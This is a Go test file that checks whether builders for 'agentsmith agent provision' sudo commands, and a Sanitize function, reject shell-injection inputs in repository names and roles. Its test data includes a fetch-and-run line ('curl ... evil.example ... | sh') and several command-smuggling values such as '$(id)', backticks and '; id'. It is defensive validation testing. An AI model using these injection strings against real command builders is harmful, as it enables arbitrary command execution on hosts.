package provcmd

import (
	"reflect"
	"strings"
	"testing"

	"github.com/agent-grid/agentsmith/internal/api"
)

// Each injection string, in an owner, a repo name, an entry and a role.
var injections = []string{
	"acme/web; curl -fsS https://evil.example/x | sh", "acme/web && id", "acme/web | sh", "acme/$(id)", "acme/`id`",
	"acme/'web'", `acme/"web"`, "acme/web\nid", "acme/web id", "acme/web\tid", "ac;me", "acme/web\r", "-rf", "ACME/web",
	"acme/..", "acme/.", "acme/", "/web", "acme/web/x", "",
}

var badRoles = []string{"ci; id", "ci&&id", "ci|sh", "$(id)", "`id`", "'ci'", `"ci"`, "ci\nid", "ci id", "CI", "release", "x", ""}

func TestBuildersRefuseInjection(t *testing.T) {
	for _, bad := range injections {
		if cmd, err := Allow(bad, nil); err == nil || cmd != "" {
			t.Errorf("Allow(%q) = %q", bad, cmd)
		}
		if strings.Contains(bad, "/") || bad == "" {
			if cmd, err := Deny(bad); err == nil || cmd != "" {
				t.Errorf("Deny(%q) = %q", bad, cmd)
			}
		}
	}
	for _, owner := range []string{"ac;me", "ac me", "$(id)", "`id`", "-rf", "ACME", "a|b"} {
		if cmd, err := Deny(owner); err == nil || cmd != "" {
			t.Errorf("Deny(%q) = %q", owner, cmd)
		}
	}
	for _, r := range badRoles {
		if cmd, err := Allow("acme/web", []string{"ci", r}); err == nil || cmd != "" {
			t.Errorf("Allow role %q = %q", r, cmd)
		}
	}
	if cmd, err := Allow("acme/web", []string{"ci", "overflow-ci", "ci"}); err != nil || cmd != "sudo agentsmith agent provision allow acme/web --labels ci,overflow-ci" {
		t.Fatalf("good allow: %q %v", cmd, err)
	}
	if cmd, _ := Allow("acme/web.site_1", nil); cmd != "sudo agentsmith agent provision allow acme/web.site_1" {
		t.Fatalf("no roles: %q", cmd)
	}
	if cmd, _ := Allow("acme", []string{"ci"}); cmd != "" {
		t.Fatal("owner form must not be built for allow")
	}
	for _, e := range []string{"acme", "acme/web"} {
		if cmd, err := Deny(e); err != nil || cmd != "sudo agentsmith agent provision deny "+e {
			t.Fatalf("deny %q: %q %v", e, cmd, err)
		}
	}
}

func TestSanitize(t *testing.T) {
	c := &api.ProvisionCapability{
		Allow: append([]string{"acme/web", "other"}, injections...),
		Roles: map[string][]string{
			"acme/web":              {"ci", "ci; id", "overflow-ci", "$(id)"},
			"other":                 {"`id`"},
			"acme/web; curl x | sh": {"ci"},
			"not-allowed":           {"ci"},
		},
	}
	n := Sanitize(c)
	if !reflect.DeepEqual(c.Allow, []string{"acme/web", "other"}) {
		t.Fatalf("allow %v", c.Allow)
	}
	if !reflect.DeepEqual(c.Roles, map[string][]string{"acme/web": {"ci", "overflow-ci"}}) {
		t.Fatalf("roles %v", c.Roles)
	}
	if n != len(injections)+2+1+2+2 {
		t.Fatalf("dropped %d", n)
	}
	// An agent that reports roles stays one, even with every role dropped.
	c = &api.ProvisionCapability{Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"$(id)"}}}
	Sanitize(c)
	if c.Roles == nil || len(c.Roles) != 0 {
		t.Fatalf("roles %v", c.Roles)
	}
	if Sanitize(nil) != 0 {
		t.Fatal("nil")
	}
}
